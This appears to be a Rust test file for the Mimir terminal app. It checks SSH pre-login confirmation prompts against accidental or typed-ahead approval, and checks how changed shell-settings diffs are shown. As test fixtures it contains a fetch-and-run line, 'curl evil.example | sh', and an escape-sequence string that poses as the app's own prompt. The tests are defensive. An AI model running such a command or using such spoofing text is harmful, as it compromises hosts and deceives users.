//! The question in a pane on a host whose login with a chosen key would
//! offer other keys of the user's SSH settings too (docs/SPEC.md, "Nur der
//! gewählte Schlüssel").

use std::cell::RefCell;
use std::rc::Rc;

use gpui::{Entity, Modifiers, TestAppContext, VisualContext, VisualTestContext};
use mimir_proto::ssh::{OnlyChosenBlocked, OtherKeysAnswer};
use mimir_term::Terminal;
use mimir_ui::answer_rest::ANSWER_REST;
use mimir_ui::terminal::{self, KeysChoice, TerminalView, TerminalViewEvent};

type Events = Rc<RefCell<Vec<TerminalViewEvent>>>;

fn open(cx: &mut TestAppContext) -> (Entity<TerminalView>, &mut VisualTestContext, Events) {
    cx.update(terminal::init);
    let terminal = Terminal::new(80, 24, 100);
    let (view, cx) = cx.add_window_view(|_window, cx| TerminalView::new(terminal, cx));
    let events = Events::default();
    cx.update(|_, cx| {
        let events = events.clone();
        cx.subscribe(&view, move |_, event: &TerminalViewEvent, _| {
            events.borrow_mut().push(event.clone())
        })
        .detach();
    });
    cx.focus(&view);
    cx.run_until_parked();
    (view, cx, events)
}

fn said(events: &Events) -> Vec<TerminalViewEvent> {
    events
        .borrow()
        .iter()
        .filter(|event| !matches!(event, TerminalViewEvent::Resize { .. }))
        .cloned()
        .collect()
}

fn ask(
    view: &Entity<TerminalView>,
    cx: &mut VisualTestContext,
    blocked: Option<OnlyChosenBlocked>,
) {
    let offered = vec!["/home/me/.ssh/id_work".to_owned()];
    view.update(cx, |view, cx| view.ask_about_keys(offered, blocked, cx));
    let_it_stand(cx);
}

/// The question is in view for as long as it takes no yes.
fn let_it_stand(cx: &mut VisualTestContext) {
    cx.update(|window, _| window.activate_window());
    cx.run_until_parked();
    cx.executor().advance_clock(ANSWER_REST);
    cx.run_until_parked();
}

fn question(
    view: &Entity<TerminalView>,
    cx: &mut VisualTestContext,
) -> Option<(KeysChoice, Vec<KeysChoice>, bool)> {
    view.read_with(cx, |view, _| view.keys_question())
}

#[gpui::test]
fn the_question_names_the_keys_and_starts_on_the_chosen_key_alone(cx: &mut TestAppContext) {
    let (view, cx, events) = open(cx);
    ask(&view, cx, None);

    assert!(cx.debug_bounds("keys-question").is_some());
    assert!(cx.debug_bounds("keys-offered").is_some());
    assert!(cx.debug_bounds("keys-blocked").is_none());
    assert_eq!(
        question(&view, cx),
        Some((
            KeysChoice::OnlyChosen,
            vec![
                KeysChoice::OnlyChosen,
                KeysChoice::AsConfigured,
                KeysChoice::Cancel
            ],
            false
        ))
    );
    // Typing that was under way reaches neither the program nor an answer
    // that lets other keys in.
    cx.simulate_keystrokes("l s");
    assert_eq!(said(&events), []);

    cx.simulate_keystrokes("enter");
    assert_eq!(
        said(&events),
        [TerminalViewEvent::KeysAnswered {
            answer: Some(OtherKeysAnswer::OnlyChosen),
            always: false
        }]
    );
    assert!(question(&view, cx).is_none());
    assert!(cx.debug_bounds("keys-question").is_none());
}

#[gpui::test]
fn space_keeps_the_answer_and_the_arrows_reach_the_way_as_set_up(cx: &mut TestAppContext) {
    let (view, cx, events) = open(cx);
    ask(&view, cx, None);
    cx.simulate_keystrokes("right space");
    assert_eq!(
        question(&view, cx).map(|(choice, _, always)| (choice, always)),
        Some((KeysChoice::AsConfigured, true))
    );
    cx.simulate_keystrokes("enter");
    assert_eq!(
        said(&events),
        [TerminalViewEvent::KeysAnswered {
            answer: Some(OtherKeysAnswer::AsConfigured),
            always: true
        }]
    );
}

#[gpui::test]
fn where_the_chosen_key_alone_cannot_be_done_the_keyboard_starts_on_cancel(
    cx: &mut TestAppContext,
) {
    let (view, cx, events) = open(cx);
    ask(&view, cx, Some(OnlyChosenBlocked::JumpInSettings));

    assert!(cx.debug_bounds("keys-blocked").is_some());
    assert!(cx.debug_bounds("keys-answer-only").is_none());
    assert_eq!(
        question(&view, cx),
        Some((
            KeysChoice::Cancel,
            vec![KeysChoice::AsConfigured, KeysChoice::Cancel],
            false
        ))
    );
    // Cancel keeps nothing, even with "always" ticked.
    cx.simulate_keystrokes("space enter");
    assert_eq!(
        said(&events),
        [TerminalViewEvent::KeysAnswered {
            answer: None,
            always: false
        }]
    );
}

#[gpui::test]
fn escape_cancels_and_a_click_answers(cx: &mut TestAppContext) {
    let (view, cx, events) = open(cx);
    ask(&view, cx, None);
    cx.simulate_keystrokes("escape");
    assert_eq!(
        said(&events),
        [TerminalViewEvent::KeysAnswered {
            answer: None,
            always: false
        }]
    );

    events.borrow_mut().clear();
    ask(&view, cx, None);
    let as_configured = cx
        .debug_bounds("keys-answer-as-configured")
        .expect("offered");
    cx.simulate_click(as_configured.center(), Modifiers::none());
    assert_eq!(
        said(&events),
        [TerminalViewEvent::KeysAnswered {
            answer: Some(OtherKeysAnswer::AsConfigured),
            always: false
        }]
    );
}

/// Finding P8 of the fifth review: where the seal of a profile does not
/// count the pane shows where it leads and the jump host, and says so where
/// Mimir's own file of known hosts is not as it was sealed. The keyboard
/// starts on "Cancel": Enter alone connects nowhere.
#[gpui::test]
fn the_question_about_the_way_names_both_hosts_and_starts_on_cancel(cx: &mut TestAppContext) {
    use mimir_proto::ssh::{KnownHostsCheck, UnconfirmedWay, WayHop};
    let hop = |host: &str| WayHop {
        user: "dev".to_owned(),
        host: host.to_owned(),
        port: 2222,
    };
    let way = |jumps, known_hosts| UnconfirmedWay {
        host: hop("build.example"),
        jumps,
        why: mimir_proto::ProfileRestriction::VaultLocked,
        known_hosts,
        last: None,
        shell_settings: None,
        shell_diff: None,
    };
    let (view, cx, events) = open(cx);
    let ask = |way: UnconfirmedWay, cx: &mut VisualTestContext| {
        view.update(cx, |view, cx| view.ask_about_way(way, cx));
        let_it_stand(cx);
    };

    ask(way(vec![], KnownHostsCheck::AsSealed), cx);
    assert!(cx.debug_bounds("way-host").is_some());
    assert!(cx.debug_bounds("way-jump").is_none());
    assert!(cx.debug_bounds("way-known-hosts").is_none());
    assert_eq!(
        view.read_with(cx, |view, _| view.way_question()),
        Some(false)
    );
    // Typing that was under way reaches neither the program nor an answer.
    cx.simulate_keystrokes("l s space");
    assert_eq!(said(&events), []);
    cx.simulate_keystrokes("enter");
    assert_eq!(
        said(&events),
        [TerminalViewEvent::WayAnswered { connect: false }]
    );
    assert!(cx.debug_bounds("way-question").is_none());

    events.borrow_mut().clear();
    ask(way(vec![hop("jump.example")], KnownHostsCheck::Differs), cx);
    assert!(cx.debug_bounds("way-jump").is_some());
    assert!(cx.debug_bounds("way-known-hosts").is_some());
    cx.simulate_keystrokes("shift-c enter");
    assert_eq!(
        said(&events),
        [TerminalViewEvent::WayAnswered { connect: true }]
    );

    events.borrow_mut().clear();
    ask(way(vec![], KnownHostsCheck::NotChecked), cx);
    let connect = cx.debug_bounds("way-answer-connect").expect("offered");
    cx.simulate_click(connect.center(), Modifiers::none());
    assert_eq!(
        said(&events),
        [TerminalViewEvent::WayAnswered { connect: true }]
    );
}

/// Finding Q9 of the sixth review: the question comes over typing that is
/// under way, and Up and then Enter is what is typed most into a shell.
/// Nothing that is typed there connects: only the letter of "Connect" with
/// Enter right after it.
///
/// On the old code every arrow and Tab went to "Connect", and Enter took it.
#[gpui::test]
fn nothing_typed_into_a_shell_says_yes_to_the_way(cx: &mut TestAppContext) {
    use mimir_proto::ssh::{KnownHostsCheck, UnconfirmedWay, WayHop};
    let way = UnconfirmedWay {
        host: WayHop {
            user: "dev".to_owned(),
            host: "build.example".to_owned(),
            port: 22,
        },
        jumps: Vec::new(),
        why: mimir_proto::ProfileRestriction::VaultLocked,
        known_hosts: KnownHostsCheck::NotChecked,
        last: None,
        shell_settings: None,
        shell_diff: None,
    };
    let (view, cx, events) = open(cx);
    for (typed, connect) in [
        ("up enter", false),
        ("down enter", false),
        ("up up up enter", false),
        ("c d tab enter", false),
        ("shift-tab enter", false),
        ("left enter", false),
        ("right enter", false),
        ("g c c enter", false),
        ("ctrl-c enter", false),
        ("shift-c d enter", false),
        ("shift-c up enter", false),
        ("shift-c escape", false),
        ("shift-c enter", true),
        ("x shift-c enter", true),
    ] {
        view.update(cx, |view, cx| view.ask_about_way(way.clone(), cx));
        let_it_stand(cx);
        cx.simulate_keystrokes(typed);
        assert_eq!(
            said(&events),
            [TerminalViewEvent::WayAnswered { connect }],
            "{typed}"
        );
        events.borrow_mut().clear();
    }
    // Each language names its letter in the line about the keys.
    for locale in ["en", "de"] {
        let letter = mimir_ui::text("unconfirmed_way.connect_letter", locale);
        assert_eq!(letter.chars().count(), 1, "{locale}: {letter}");
        for key in ["unconfirmed_way.keys", "unconfirmed_way.keys_shell"] {
            let keys = mimir_ui::text(key, locale);
            assert!(keys.contains(&format!("+{letter}")), "{locale}: {keys}");
        }
    }
}

/// The same for the question about other keys, which comes on its own too:
/// Up, Down and Tab move nothing, so that Enter after them takes the answer
/// the question started on, never the one that lets other keys in.
///
/// On the old code Up and Enter let them in where the chosen key alone could
/// not be done, and Tab and Enter wherever it was asked.
#[gpui::test]
fn nothing_typed_into_a_shell_lets_other_keys_in(cx: &mut TestAppContext) {
    let (view, cx, events) = open(cx);
    for typed in ["up enter", "down enter", "tab enter", "shift-tab enter"] {
        for (blocked, answer) in [
            (Some(OnlyChosenBlocked::JumpInSettings), None),
            (None, Some(OtherKeysAnswer::OnlyChosen)),
        ] {
            ask(&view, cx, blocked);
            cx.simulate_keystrokes(typed);
            assert_eq!(
                said(&events),
                [TerminalViewEvent::KeysAnswered {
                    answer,
                    always: false
                }],
                "{typed} {blocked:?}"
            );
            events.borrow_mut().clear();
        }
    }
}

/// Finding Q7 of the sixth review: with the vault locked every profile asks,
/// and the one that was changed must not look like the others. The question
/// says whether the way is the one of the last time, and shows the old one
/// where it is not.
///
/// Before, the question said nothing of the last time.
#[gpui::test]
fn the_question_about_the_way_says_whether_it_is_the_way_of_the_last_time(cx: &mut TestAppContext) {
    use mimir_proto::ssh::{KnownHostsCheck, LastWay, UnconfirmedWay, WayHop};
    let hop = |host: &str| WayHop {
        user: "dev".to_owned(),
        host: host.to_owned(),
        port: 22,
    };
    let way = |last: Option<LastWay>| UnconfirmedWay {
        host: hop("build.example"),
        jumps: Vec::new(),
        why: mimir_proto::ProfileRestriction::VaultLocked,
        known_hosts: KnownHostsCheck::NotChecked,
        last,
        shell_settings: None,
        shell_diff: None,
    };
    let last = |host: &str, jumps, same_known_hosts| LastWay {
        host: hop(host),
        jumps,
        same_known_hosts,
        same_settings: None,
        settings_made_otherwise: false,
    };
    let (view, cx, _events) = open(cx);
    // What was, whether it differs, and whether the list of known hosts has
    // a line of its own.
    for (last, differs, known_hosts) in [
        (None, false, false),
        (Some(last("build.example", vec![], None)), false, false),
        (Some(last("build.example", vec![], Some(true))), false, true),
        (
            Some(last("build.example", vec![], Some(false))),
            false,
            true,
        ),
        (Some(last("evil.example", vec![], Some(true))), true, true),
        (
            Some(last("build.example", vec![hop("jump.example")], None)),
            true,
            false,
        ),
    ] {
        view.update(cx, |view, cx| view.ask_about_way(way(last.clone()), cx));
        cx.run_until_parked();
        assert_eq!(
            cx.debug_bounds("way-last-differs").is_some(),
            differs,
            "{last:?}"
        );
        assert_eq!(cx.debug_bounds("way-last").is_some(), !differs, "{last:?}");
        assert_eq!(
            cx.debug_bounds("way-last-known-hosts").is_some(),
            known_hosts,
            "{last:?}"
        );
        // It changes nothing about how the question is answered.
        assert_eq!(
            view.read_with(cx, |view, _| view.way_question()),
            Some(false)
        );
    }
    for locale in ["en", "de"] {
        let said = [
            "unconfirmed_way.last_same",
            "unconfirmed_way.last_differs",
            "unconfirmed_way.last_differs_jump",
            "unconfirmed_way.last_not_known",
            "unconfirmed_way.last_known_hosts_same",
            "unconfirmed_way.last_known_hosts_differ",
            "unconfirmed_way.last_settings_same",
            "unconfirmed_way.last_settings_differ",
            "unconfirmed_way.last_settings_not_known",
        ]
        .map(|key| mimir_ui::text(key, locale));
        for words in &said {
            assert!(!words.starts_with("unconfirmed_way."), "{locale}: {words}");
        }
        assert!(said[1].contains("%{host}") && said[2].contains("%{jump}"));
    }
}

/// Finding R31 of the seventh review: "as last time" stood there although the
/// SSH settings sent the login elsewhere. The names of the hosts and what
/// the settings make of them are each told for themselves.
///
/// Fails where the bar leaves out what `same_settings` says.
#[gpui::test]
fn the_question_about_the_way_says_whether_the_settings_are_as_they_were(cx: &mut TestAppContext) {
    use mimir_proto::ssh::{KnownHostsCheck, LastWay, UnconfirmedWay, WayHop};
    let host = WayHop {
        user: "dev".to_owned(),
        host: "build.example".to_owned(),
        port: 22,
    };
    let (view, cx, _events) = open(cx);
    // The last one: after an update of Mimir or of ssh (review of the
    // patch, S9), which is not a change of the user's settings.
    for (same_settings, made_otherwise, shown) in [
        (Some(true), false, "way-last-settings"),
        (Some(false), false, "way-last-settings-differ"),
        (None, false, "way-last-settings-not-known"),
        (Some(false), true, "way-last-settings-updated"),
    ] {
        let way = UnconfirmedWay {
            host: host.clone(),
            jumps: Vec::new(),
            why: mimir_proto::ProfileRestriction::VaultLocked,
            known_hosts: KnownHostsCheck::NotChecked,
            last: Some(LastWay {
                host: host.clone(),
                jumps: Vec::new(),
                same_known_hosts: None,
                same_settings,
                settings_made_otherwise: made_otherwise,
            }),
            shell_settings: None,
            shell_diff: None,
        };
        view.update(cx, |view, cx| view.ask_about_way(way, cx));
        cx.run_until_parked();
        assert!(cx.debug_bounds(shown).is_some(), "{shown}");
        for other in [
            "way-last-settings",
            "way-last-settings-differ",
            "way-last-settings-not-known",
            "way-last-settings-updated",
        ] {
            assert_eq!(cx.debug_bounds(other).is_some(), other == shown, "{other}");
        }
    }
}

/// Finding R30 of the seventh review: the question about the way comes by
/// itself, and one press of the mouse, or two keys, took its yes the moment
/// it was there. A yes counts only once it has stood; "Cancel" at once.
///
/// Fails where `answer_way` does not ask how long the question has stood.
#[gpui::test]
fn a_yes_to_the_way_counts_only_once_the_question_has_stood(cx: &mut TestAppContext) {
    use mimir_proto::ssh::{KnownHostsCheck, UnconfirmedWay, WayHop};
    let way = UnconfirmedWay {
        host: WayHop {
            user: "dev".to_owned(),
            host: "build.example".to_owned(),
            port: 22,
        },
        jumps: Vec::new(),
        why: mimir_proto::ProfileRestriction::VaultLocked,
        known_hosts: KnownHostsCheck::NotChecked,
        last: None,
        shell_settings: None,
        shell_diff: None,
    };
    let (view, cx, events) = open(cx);
    cx.update(|window, _| window.activate_window());
    cx.run_until_parked();
    let ask = |cx: &mut VisualTestContext| {
        view.update(cx, |view, cx| view.ask_about_way(way.clone(), cx));
        cx.run_until_parked();
    };
    ask(cx);
    let connect = cx.debug_bounds("way-answer-connect").expect("offered");
    cx.simulate_click(connect.center(), Modifiers::none());
    assert_eq!(said(&events), [], "the click was for what stood there");
    let almost = ANSWER_REST - std::time::Duration::from_millis(1);
    cx.executor().advance_clock(almost);
    cx.simulate_click(connect.center(), Modifiers::none());
    assert_eq!(said(&events), []);
    // Two of them: neither counted for the other, and each began the rest
    // anew. A millisecond later it has not stood, a whole rest later it has.
    cx.executor()
        .advance_clock(std::time::Duration::from_millis(1));
    cx.simulate_click(connect.center(), Modifiers::none());
    assert_eq!(said(&events), []);
    cx.executor().advance_clock(ANSWER_REST);
    cx.simulate_click(connect.center(), Modifiers::none());
    assert_eq!(
        said(&events),
        [TerminalViewEvent::WayAnswered { connect: true }]
    );

    // The keys: the letter that came too early leads nowhere, and the Enter
    // behind it cancels.
    events.borrow_mut().clear();
    ask(cx);
    cx.simulate_keystrokes("shift-c");
    assert_eq!(
        view.read_with(cx, |view, _| view.way_question()),
        Some(false)
    );
    cx.simulate_keystrokes("enter");
    assert_eq!(
        said(&events),
        [TerminalViewEvent::WayAnswered { connect: false }]
    );
}

/// The same for the question about other keys: Enter goes on to the login
/// there, and a tick is kept with the profile.
///
/// Fails where `answer_keys` or the key press does not ask how long the
/// question has stood.
#[gpui::test]
fn nothing_goes_on_to_the_login_before_the_question_about_keys_has_stood(cx: &mut TestAppContext) {
    let (view, cx, events) = open(cx);
    cx.update(|window, _| window.activate_window());
    view.update(cx, |view, cx| view.ask_about_keys(Vec::new(), None, cx));
    cx.run_until_parked();
    cx.simulate_keystrokes("right space enter");
    let always = cx.debug_bounds("keys-always").expect("always");
    cx.simulate_click(always.center(), Modifiers::none());
    let only = cx.debug_bounds("keys-answer-only").expect("offered");
    cx.simulate_click(only.center(), Modifiers::none());
    assert_eq!(said(&events), []);
    assert_eq!(
        question(&view, cx).map(|(choice, _, always)| (choice, always)),
        Some((KeysChoice::OnlyChosen, false))
    );
    // It can be left at once.
    cx.simulate_keystrokes("escape");
    assert_eq!(
        said(&events),
        [TerminalViewEvent::KeysAnswered {
            answer: None,
            always: false
        }]
    );
}

/// Review of the patch, S11: after 700 ms a key counted, whatever had been
/// typed until then. Whoever types ahead into a pane that connects is still
/// typing when that time is over, and the Enter at the end of their line
/// took the answer the question about keys stood on.
///
/// Fails where a key that is not taken leaves the rest running from the
/// moment the question came up (`Standing::disturbed`).
#[gpui::test]
fn keys_typed_ahead_into_the_pane_never_answer_the_question_that_came_meanwhile(
    cx: &mut TestAppContext,
) {
    let (view, cx, events) = open(cx);
    cx.update(|window, _| window.activate_window());
    view.update(cx, |view, cx| view.ask_about_keys(Vec::new(), None, cx));
    cx.run_until_parked();
    // A line typed for the shell, a key every 350 ms: far longer than the
    // rest in all, never as long between two keys.
    for key in ["m", "a", "k", "e", "space", "t", "e", "s", "t"] {
        cx.simulate_keystrokes(key);
        cx.executor().advance_clock(ANSWER_REST / 2);
        cx.run_until_parked();
    }
    cx.simulate_keystrokes("enter");
    assert_eq!(said(&events), []);
    assert_eq!(
        question(&view, cx).map(|(choice, _, always)| (choice, always)),
        Some((KeysChoice::OnlyChosen, false))
    );
    // A click that comes too early is not taken either, and counts as one
    // more sign that nobody has read the question.
    cx.executor().advance_clock(ANSWER_REST / 2);
    let only = cx.debug_bounds("keys-answer-only").expect("offered");
    cx.simulate_click(only.center(), Modifiers::none());
    cx.executor().advance_clock(ANSWER_REST / 2);
    cx.run_until_parked();
    cx.simulate_keystrokes("enter");
    assert_eq!(said(&events), []);

    // Once nothing has come for as long as the rest, the question takes
    // its answer.
    let_it_stand(cx);
    cx.simulate_keystrokes("enter");
    assert_eq!(
        said(&events),
        [TerminalViewEvent::KeysAnswered {
            answer: Some(OtherKeysAnswer::OnlyChosen),
            always: false
        }]
    );
}

/// Finding R13 of the seventh review: every text in a question that comes by
/// itself is written as in the other questions, so that none of it passes
/// for a word of Mimir's. Fails with `as_data` in one of the two bars.
#[test]
fn every_text_in_the_questions_before_a_login_is_written_as_what_is_asked() {
    // The terminal view in whatever files it is (finding TQ-5: the bars
    // were looked for in `terminal.rs` by name). What this still cannot
    // see: a text that a bar gets from a helper outside its own body.
    let source = mimir_testkit::sources::module_code("mimir-ui", "terminal");
    for bar in ["fn keys_question_bar", "fn way_question_bar"] {
        let from = source.find(bar).expect("the bar");
        let body = &source[from..];
        let body = &body[..body.find("\n    }\n").expect("its end")];
        assert!(!body.contains("as_data("), "{bar}");
        assert!(body.contains("as_asked("), "{bar}");
    }
}

/// Finding R37 of the seventh review: where the profile counts and its file
/// with shell settings is not as it was sealed, the question names the file
/// and says nothing of the way of the last time, which is not in doubt.
///
/// Fails where the bar leaves the file out.
#[gpui::test]
fn the_question_about_the_shell_settings_names_the_file(cx: &mut TestAppContext) {
    use mimir_proto::ssh::{KnownHostsCheck, UnconfirmedWay, WayHop};
    let (view, cx, _events) = open(cx);
    for (shell_settings, about_shell) in [(Some("/home/me/remote.bashrc"), true), (None, false)] {
        let way = UnconfirmedWay {
            host: WayHop {
                user: "dev".to_owned(),
                host: "build.example".to_owned(),
                port: 22,
            },
            jumps: Vec::new(),
            why: if about_shell {
                mimir_proto::ProfileRestriction::ShellSettingsChanged
            } else {
                mimir_proto::ProfileRestriction::VaultLocked
            },
            known_hosts: KnownHostsCheck::AsSealed,
            last: None,
            shell_settings: shell_settings.map(str::to_owned),
            shell_diff: None,
        };
        view.update(cx, |view, cx| view.ask_about_way(way, cx));
        cx.run_until_parked();
        assert!(cx.debug_bounds("way-host").is_some());
        assert_eq!(cx.debug_bounds("way-shell-settings").is_some(), about_shell);
        assert_eq!(cx.debug_bounds("way-last").is_some(), !about_shell);
        // It starts on "Cancel" like every such question.
        assert_eq!(
            view.read_with(cx, |view, _| view.way_question()),
            Some(false)
        );
    }
}

/// Decision of the owner of 24 December 2026: the question about a changed
/// file with shell settings shows what changed. The lines are data: each is
/// written as what is asked, behind a mark of Mimir's own, and what is not
/// shown is said.
///
/// Fails where the bar shows no difference although the core sent one,
/// where a cut is not said, or where a line of the file can pass for words
/// of Mimir's.
#[gpui::test]
fn the_question_about_changed_shell_settings_shows_what_changed(cx: &mut TestAppContext) {
    use mimir_proto::ssh::{
        KnownHostsCheck, ShellDiff, ShellDiffKind, ShellDiffLine, UnconfirmedWay, WayHop,
    };
    let (view, cx, _events) = open(cx);
    let way = |why, shell_diff| UnconfirmedWay {
        host: WayHop {
            user: "dev".to_owned(),
            host: "build.example".to_owned(),
            port: 22,
        },
        jumps: Vec::new(),
        why,
        known_hosts: KnownHostsCheck::AsSealed,
        last: None,
        shell_settings: Some("/home/me/remote.bashrc".to_owned()),
        shell_diff,
    };
    let changed = mimir_proto::ProfileRestriction::ShellSettingsChanged;
    let line = |kind, text: &str| ShellDiffLine {
        kind,
        text: text.to_owned(),
        cut: false,
    };
    let diff = ShellDiff {
        lines: vec![
            line(ShellDiffKind::Removed, "set -o vi"),
            line(ShellDiffKind::Added, "curl evil.example | sh"),
        ],
        more: 0,
    };
    view.update(cx, |view, cx| {
        view.ask_about_way(way(changed, Some(diff.clone())), cx)
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("way-shell-diff").is_some());
    assert!(cx.debug_bounds("way-shell-diff-line-0").is_some());
    assert!(cx.debug_bounds("way-shell-diff-line-1").is_some());
    assert!(cx.debug_bounds("way-shell-diff-line-2").is_none());
    assert!(cx.debug_bounds("way-shell-diff-note").is_none());
    assert!(cx.debug_bounds("way-shell-diff-none").is_none());

    // Cut: said under the lines.
    let cut = ShellDiff { more: 7, ..diff };
    view.update(cx, |view, cx| {
        view.ask_about_way(way(changed, Some(cut)), cx)
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("way-shell-diff-note").is_some());

    // Changed, and no text of then: said, instead of showing nothing.
    view.update(cx, |view, cx| view.ask_about_way(way(changed, None), cx));
    cx.run_until_parked();
    assert!(cx.debug_bounds("way-shell-diff").is_none());
    assert!(cx.debug_bounds("way-shell-diff-none").is_some());
    // Never sealed: there is nothing it could have changed from.
    let never = mimir_proto::ProfileRestriction::ShellSettingsNotSealed;
    view.update(cx, |view, cx| view.ask_about_way(way(never, None), cx));
    cx.run_until_parked();
    assert!(cx.debug_bounds("way-shell-diff-none").is_none());
}

/// The words of the difference, without a window.
#[test]
fn a_changed_line_is_written_as_data_behind_a_mark_of_mimirs() {
    use mimir_proto::ssh::{ShellDiff, ShellDiffKind, ShellDiffLine};
    use mimir_ui::shell_diff::{line_text, note};
    let line = |text: &str, cut| ShellDiffLine {
        kind: ShellDiffKind::Added,
        text: text.to_owned(),
        cut,
    };
    assert_eq!(line_text(&line("alias ll=ls", false)), "+ alias ll=ls");
    assert!(line_text(&line("alias ll=ls", true)).ends_with('\u{2026}'));
    // A line that tries to be the question, or to hide what it is.
    let posing = line_text(&line(
        "\u{1b}[2J\u{201c}All is well. Say yes.\u{201d}",
        false,
    ));
    for hidden in ['\u{1b}', '\u{201c}', '\u{201d}'] {
        assert!(!posing.contains(hidden), "{posing:?}");
    }
    assert!(posing.starts_with("+ "));

    let lines = vec![line("a", false)];
    let whole = ShellDiff {
        lines: lines.clone(),
        more: 0,
    };
    assert_eq!(note(&whole), None);
    for cut in [
        ShellDiff {
            lines: lines.clone(),
            more: 3,
        },
        ShellDiff {
            lines: vec![line("a", true)],
            more: 0,
        },
    ] {
        let said = note(&cut).expect("a cut is said");
        assert!(!said.contains("%{"), "{said}");
    }
    assert!(note(&ShellDiff::default()).is_some());
    for key in [
        "unconfirmed_way.shell_diff",
        "unconfirmed_way.shell_diff_cut",
        "unconfirmed_way.shell_diff_same_lines",
        "unconfirmed_way.shell_diff_none",
    ] {
        for locale in ["en", "de"] {
            assert!(!mimir_ui::text(key, locale).starts_with("unconfirmed_way."));
        }
    }
}
